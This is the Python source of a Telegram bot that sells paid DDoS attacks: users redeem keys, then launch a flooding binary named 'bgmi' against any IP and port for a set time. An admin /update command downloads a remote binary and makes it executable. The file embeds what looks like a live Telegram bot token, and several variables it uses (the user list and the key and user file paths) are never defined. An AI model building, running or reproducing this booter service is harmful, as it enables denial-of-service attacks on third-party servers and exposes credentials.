import telebot
import subprocess
import datetime
import os
import random
import string
import time
import threading
import json
import re
import sys
import requests

# ========================================================
# 🔒 [ SECURITY & INTEGRITY SYSTEM]
# ========================================================
REAL_OWNER = "@yaseen3231"
REMOTE_UPDATE_URL = "https://raw.githubusercontent.com/your-repo/master/bgmi" # अपना लिंक यहाँ बदलें

def check_security():
    with open(__file__, 'r') as f:
        content = f.read()
        if REAL_OWNER not in content:
            return False
    return True

def security_error_msg(chat_id):
    error_text = f"❌ <b>𝐒𝐄𝐂𝐔𝐑𝐈𝐓𝐘 𝐀𝐋𝐄𝐑𝐓</b> ❌\n━━━━━━━━━━━━━━━━━━━━━\n⚠️ <b>ERROR:</b> OWNER NAME MODIFIED!\n👤 <b>REAL OWNER:</b> {REAL_OWNER}\n━━━━━━━━━━━━━━━━━━━━━\nबोट की कोडिंग के साथ छेड़छाड़ की गई है।"
    bot.send_message(chat_id, error_text, parse_mode="HTML")

# बोट शुरू होते ही सुरक्षा की जांच करेगा
if not check_security():
    print(f"❌ TAMPERING DETECTED! REAL OWNER IS {REAL_OWNER}")
    sys.exit(1)
    
# --- [DEVELOPER FILE LOCK SYSTEM] ---
def verify_developer_file():
    dev_file = "developer.txt"
    
    # 1. चेक करना कि क्या फाइल मौजूद है
    if not os.path.exists(dev_file):
        print("❌ CRITICAL ERROR: developer.txt is missing!")
        sys.exit(1) # बोट क्रैश हो जाएगा

    # 2. चेक करना कि क्या फाइल में आपका नाम है
    with open(dev_file, 'r') as f:
        content = f.read()
        if "@yaseen3231" not in content or "Dipanshu" not in content:
            print("❌ TAMPERING DETECTED in developer.txt!")
            sys.exit(1) # नाम बदलने पर क्रैश

# बोट शुरू होने से पहले इसे चलाएं
verify_developer_file()

# --- CONFIGURATION LOAD ---
with open('config.json') as f:
    config = json.load(f)

bot = telebot.TeleBot(config['@8127406212:AAGUxeQKtwrEbNlLJetkWtkpMSVy-lRxuWg'])
admin_id = [str(config['6654723808'])]

# Global States
active_attacks = {} 
user_cooldowns = {}
COOLDOWN_TIME = 80 
MAX_SLOTS = 5 
MAINTENANCE_MODE = False

# --- [AUTOMATIC FILE INITIALIZATION] ---
FILES = {
    "users.txt": "",
    "key.txt": "",
    "redeem.txt": "--- REDEEMED KEYS LOG ---\n",
    "userdetailskey.txt": "--- USER ACCESS DETAILS ---\n"
}

for filename, initial_content in FILES.items():
    if not os.path.exists(filename):
        with open(filename, "w") as f:
            f.write(initial_content)
        print(f"✅ Created missing file: {filename}")

# --- [REDEEM LOGIC UPDATE] ---
def log_redeem_details(user_id, key):
    # इस्तेमाल हुई की को अलग फाइल में सेव करना
    with open("redeem.txt", "a") as f:
        f.write(f"Key: {key} | Used by: {user_id} | Date: {datetime.datetime.now()}\n")
    
    # यूजर और उसकी की का मैप बनाना
    with open("userdetailskey.txt", "a") as f:
        f.write(f"UserID: {user_id} <-> ActiveKey: {key}\n")
        
# --- HELPER FUNCTIONS ---
def run_attack_process(chat_id, target, port, duration, threads):
    try:
        # बाइनरी को कमांड भेजना
        full_command = f"./bgmi {target} {port} {duration} {threads}"
        
        # .wait() का इस्तेमाल करने से पाइथन तब तक रुकेगा जब तक बाइनरी खत्म न हो जाए
        process = subprocess.Popen(full_command, shell=True)
        
        # यह लाइन बाइनरी के खत्म होने का इंतज़ार करेगी
        process.wait() 

        # जब बाइनरी अपना काम (Attack) पूरा कर लेगी, तभी नीचे वाला कोड चलेगा
        user_cooldowns[str(chat_id)] = time.time()
        
        finished_text = (
            f"✅ <b>𝐀𝐓𝐓𝐀𝐂𝐊 𝐅𝐈𝐍𝐈𝐒𝐇𝐄𝐃 𝐒𝐔𝐂𝐂𝐄𝐒𝐒𝐅𝐔𝐋𝐋𝐘</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━━━\n"
            f"📍 <b>𝐓𝐚𝐫𝐠𝐞𝐭:</b> <code>{target}</code>\n"
            f"🔌 <b>𝐏𝐨𝐫𝐭:</b> <code>{port}</code>\n"
            f"⏳ <b>𝐒𝐭𝐚𝐭𝐮𝐬:</b> Binary Process Completed\n"
            f"━━━━━━━━━━━━━━━━━━━━━━\n"
            f"🚀 <b>𝐎𝐰𝐧𝐞𝐫:</b> {REAL_OWNER}"
        )
        bot.send_message(chat_id, finished_text, parse_mode="HTML")

    except Exception as e:
        bot.send_message(chat_id, f"❌ <b>Error:</b> Attack interrupted or binary failed.")
    finally:
        if chat_id in active_attacks:
            del active_attacks[chat_id]

# --- USER COMMANDS (ALL ADDED) ---
@bot.message_handler(commands=['start'])
def welcome_start(message):
    if not check_security(): security_error_msg(message.chat.id); return
    
    # developer.txt से जानकारी पढ़ना
    with open("developer.txt", "r") as f:
        dev_info = f.read()

    welcome_text = (
        f"🛡️ <b>𝐃𝐄𝐕𝐄𝐋𝐎𝐏𝐄𝐑 𝐃𝐄𝐓𝐀𝐈𝐋𝐒:</b>\n"
        f"<code>{dev_info}</code>\n"
        f"━━━━━━━━━━━━━━━━━━━━━\n"
        f"𝐖𝐞𝐥𝐜𝐨𝐦𝐞 𝐭𝐨 𝐃𝐑𝐗 𝐄𝐝𝐢𝐭𝐢𝐨𝐧 {message.from_user.first_name}!\n\n"
        f"🎯 /bgmi : Start Attack\n"
        f"📊 /status : Live Status\n"
        f"📦 /myinfo : User Info\n"
        f"💎 /plan : Check Plans\n"
        f"⚙️ /redeem : Activate Key\n"
        f"❓ /help : All Commands\n\n"
        f"🚀 <b>𝐎𝐰𝐧𝐞𝐫:</b> {REAL_OWNER}"
    )
    bot.reply_to(message, welcome_text, parse_mode="HTML")

@bot.message_handler(commands=['help'])
def show_help(message):
    if not check_security(): security_error_msg(message.chat.id); return
    help_text = f"🌟 <b>𝐃𝐑𝐗 𝐇𝐄𝐋𝐏 𝐌𝐄𝐍𝐔</b> 🌟\n━━━━━━━━━━━━━━━━━━━━━━\n"
    help_text += "/bgmi - Attack\n/status - Live\n/plan - Price\n/redeem - Key\n/myinfo - Stats\n"
    if str(message.chat.id) in admin_id:
        help_text += "\n👑 <b>ADMIN:</b>\n/genkey, /broadcast, /maintenance, /update, /add, /remove"
    help_text += f"\n━━━━━━━━━━━━━━━━━━━━━━\n🚀 <b>𝐎𝐰𝐧𝐞𝐫:</b> {REAL_OWNER}"
    bot.send_message(message.chat.id, help_text, parse_mode="HTML")

@bot.message_handler(commands=['myinfo'])
def my_info(message):
    uid = str(message.chat.id)
    status = "Premium User" if uid in allowed_user_ids else "Free User"
    info = (
        f"👤 <b>𝐔𝐒𝐄𝐑 𝐈𝐍𝐅𝐎𝐑𝐌𝐀𝐓𝐈𝐎𝐍</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━━\n"
        f"🆔 ID: <code>{uid}</code>\n"
        f"🛡️ Status: {status}\n"
        f"🚀 <b>𝐎𝐰𝐧𝐞𝐫:</b> {REAL_OWNER}"
    )
    bot.reply_to(message, info, parse_mode="HTML")

@bot.message_handler(commands=['plan'])
def ddos_plan(message):
    plans = (
        f"💎 <b>𝐃𝐃𝐎𝐒 𝐏𝐋𝐀𝐍𝐒</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━━\n"
        f"1 Day: ₹XX\n1 Week: ₹XX\n1 Month: ₹XX\n"
        f"━━━━━━━━━━━━━━━━━━━━━\n"
        f"🚀 <b>𝐎𝐰𝐧𝐞𝐫:</b> {REAL_OWNER}"
    )
    bot.reply_to(message, plans, parse_mode="HTML")

@bot.message_handler(commands=['bgmi'])
def handle_bgmi(message):
    if not check_security(): security_error_msg(message.chat.id); return
    user_id = str(message.chat.id)
    if user_id not in allowed_user_ids:
        bot.reply_to(message, f"🚫 <b>No Active Plan!</b>\n🚀 <b>𝐎𝐰𝐧𝐞𝐫:</b> {REAL_OWNER}", parse_mode="HTML")
        return
    if len(active_attacks) >= MAX_SLOTS:
        bot.reply_to(message, f"⚠️ <b>𝐒𝐋𝐎𝐓𝐒 𝐅𝐔𝐋𝐋 (5/5)</b>")
        return
    
    current_time = time.time()
    if user_id in user_cooldowns and (current_time - user_cooldowns[user_id] < COOLDOWN_TIME):
        bot.reply_to(message, f"⏳ <b>𝐂𝐎𝐎𝐋𝐃𝐎𝐖𝐍 𝐀𝐂𝐓𝐈𝐕𝐄</b> ({int(COOLDOWN_TIME - (current_time - user_cooldowns[user_id]))}s)")
        return

    command = message.text.split()
    if len(command) != 4:
        bot.reply_to(message, f"✅ <b>Usage:</b> <code>/bgmi <ip> <port> <time></code>", parse_mode="HTML")
        return

    target, port, duration = command[1], command[2], int(command[3])
    threads = random.randint(3000, 5000)
    active_attacks[message.chat.id] = {"ip": target, "port": port, "end_time": current_time + duration}
    
    bot.reply_to(message, f"🚀 <b>𝐀𝐓𝐓𝐀𝐂𝐊 𝐒𝐓𝐀𝐑𝐓𝐄𝐃</b>\n🚀 <b>𝐎𝐰𝐧𝐞𝐫:</b> {REAL_OWNER}", parse_mode="HTML")
    threading.Thread(target=run_attack_process, args=(message.chat.id, target, port, duration, threads)).start()

@bot.message_handler(commands=['status'])
def live_status_progress(message):
    if not check_security(): security_error_msg(message.chat.id); return
    chat_id = message.chat.id
    if chat_id not in active_attacks:
        bot.reply_to(message, "❌ <b>No active attack!</b>", parse_mode="HTML")
        return

    sent_msg = bot.reply_to(message, "📊 <b>𝐅𝐞𝐭𝐜𝐡𝐢𝐧𝐠 𝐃𝐑𝐗 𝐒𝐭𝐚𝐭𝐮𝐬...</b>", parse_mode="HTML")

    def update_progress():
        while chat_id in active_attacks:
            atk = active_attacks[chat_id]
            remaining = int(atk["end_time"] - time.time())
            if remaining <= 0: break
            
            percentage = min(100, max(0, int(((240 - remaining) / 240) * 100)))
            bar = "█" * int(percentage/10) + "░" * (10 - int(percentage/10))
            
            response = (
                f"🚀 <b>𝐃𝐑𝐗 𝐀𝐭𝐭𝐚𝐜𝐤 𝐋𝐢𝐯𝐞</b>\n"
                f"━━━━━━━━━━━━━━━━━━━━━\n"
                f"📍 <b>𝐈𝐏:</b> <code>{atk['ip']}</code>\n"
                f"⏳ <b>𝐑𝐞𝐦𝐚𝐢𝐧𝐢𝐧𝐠:</b> {remaining}s\n"
                f"📊 <b>𝐏𝐫𝐨𝐠𝐫𝐞𝐬𝐬:</b> [<code>{bar}</code>] {percentage}%\n"
                f"━━━━━━━━━━━━━━━━━━━━━\n"
                f"🚀 <b>𝐎𝐰𝐧𝐞𝐫:</b> {REAL_OWNER}"
            )
            try: bot.edit_message_text(response, chat_id=chat_id, message_id=sent_msg.message_id, parse_mode="HTML")
            except: break
            time.sleep(4) 
        try: bot.edit_message_text(f"✅ <b>𝐀𝐭𝐭𝐚𝐜𝐤 𝐂𝐨𝐦𝐩𝐥𝐞𝐭𝐞𝐝!</b>\n🚀 <b>𝐎𝐰𝐧𝐞𝐫:</b> {REAL_OWNER}", chat_id=chat_id, message_id=sent_msg.message_id, parse_mode="HTML")
        except: pass

    threading.Thread(target=update_progress).start()

# --- ADMIN & REDEEM COMMANDS ---

@bot.message_handler(commands=['genkey'])
def gen_key(message):
    if not check_security(): security_error_msg(message.chat.id); return
    if str(message.chat.id) in admin_id:
        command = message.text.split()
        if len(command) == 3: 
            time_val = command[2]
            key = f"YASEEN-{''.join(random.choices(string.ascii_uppercase + string.digits, k=4))}"
            with open(KEY_FILE, "a") as f: f.write(f"{key}|{time_val}\n")
            bot.reply_to(message, f"🔑 <b>𝐊𝐞𝐲:</b> <code>{key}</code>\n⏳ <b>𝐕𝐚𝐥𝐢𝐝𝐢𝐭𝐲:</b> {time_val}", parse_mode="HTML")

@bot.message_handler(commands=['redeem'])
def redeem_key(message):
    if not check_security(): security_error_msg(message.chat.id); return
    user_id = str(message.chat.id)
    command = message.text.split()
    if len(command) != 2: return
    key_input = command[1]
    
    found = False
    new_keys = []
    if os.path.exists(KEY_FILE):
        with open(KEY_FILE, "r") as f:
            for line in f:
                k, t = line.strip().split('|')
                if k == key_input: found = True
                else: new_keys.append(line)
    
    if found:
        with open(KEY_FILE, "w") as f: f.writelines(new_keys)
        if user_id not in allowed_user_ids:
            allowed_user_ids.append(user_id)
            with open(USER_FILE, "a") as f: f.write(f"{user_id}\n")
        bot.reply_to(message, f"✅ <b>𝐑𝐞𝐝𝐞𝐞𝐦 𝐒𝐮𝐜𝐜𝐞𝐬𝐬𝐟𝐮𝐥!</b>\n🚀 <b>𝐎𝐰𝐧𝐞𝐫:</b> {REAL_OWNER}", parse_mode="HTML")
    else: bot.reply_to(message, f"❌ Invalid Key", parse_mode="HTML")

@bot.message_handler(commands=['broadcast'])
def broadcast(message):
    if not check_security(): security_error_msg(message.chat.id); return
    if str(message.chat.id) in admin_id:
        msg_parts = message.text.split(maxsplit=1)
        if len(msg_parts) > 1:
            msg = msg_parts[1]
            for uid in allowed_user_ids:
                try: bot.send_message(uid, f"📢 <b>𝐍𝐎𝐓𝐈𝐂𝐄:</b> {msg}\n🚀 <b>𝐎𝐰𝐧𝐞𝐫:</b> {REAL_OWNER}", parse_mode="HTML")
                except: pass

@bot.message_handler(commands=['update'])
def update_files(message):
    if str(message.chat.id) in admin_id: # केवल तुम (Admin) ही कर सकते हो
        bot.reply_to(message, "⏳ <b>𝐅𝐞𝐭𝐜𝐡𝐢𝐧𝐠 𝐧𝐞𝐰 𝐛𝐢𝐧𝐚𝐫𝐲 𝐟𝐢𝐥𝐞 𝐟𝐫𝐨𝐦 𝐃𝐑𝐗 𝐆𝐚𝐭𝐞𝐰𝐚𝐲...</b>", parse_mode="HTML")
        try:
            # यह तुम्हारे दिए हुए लिंक से फाइल उठाएगा
            r = requests.get(REMOTE_UPDATE_URL) 
            with open("bgmi", "wb") as f:
                f.write(r.content) # फाइल को 'bgmi' नाम से सेव करेगा
            
            # फाइल को चलने की ताकत (Permission) देना
            os.chmod("bgmi", 0o777) 
            
            bot.reply_to(message, "✅ <b>𝐃𝐑𝐗 𝐁𝐢𝐧𝐚𝐫𝐲 𝐔𝐩𝐝𝐚𝐭𝐞𝐝 𝐒𝐮𝐜𝐜𝐞𝐬𝐬𝐟𝐮𝐥𝐥𝐲!</b>\nबोट अब नई फाइल का इस्तेमाल करेगा।", parse_mode="HTML")
        except Exception as e:
            bot.reply_to(message, f"❌ <b>𝐔𝐩𝐝𝐚𝐭𝐞 𝐅𝐚𝐢𝐥𝐞𝐝:</b> {e}")

print(f"bot Master Bot Active... Owner: {REAL_OWNER}")
bot.infinity_polling()
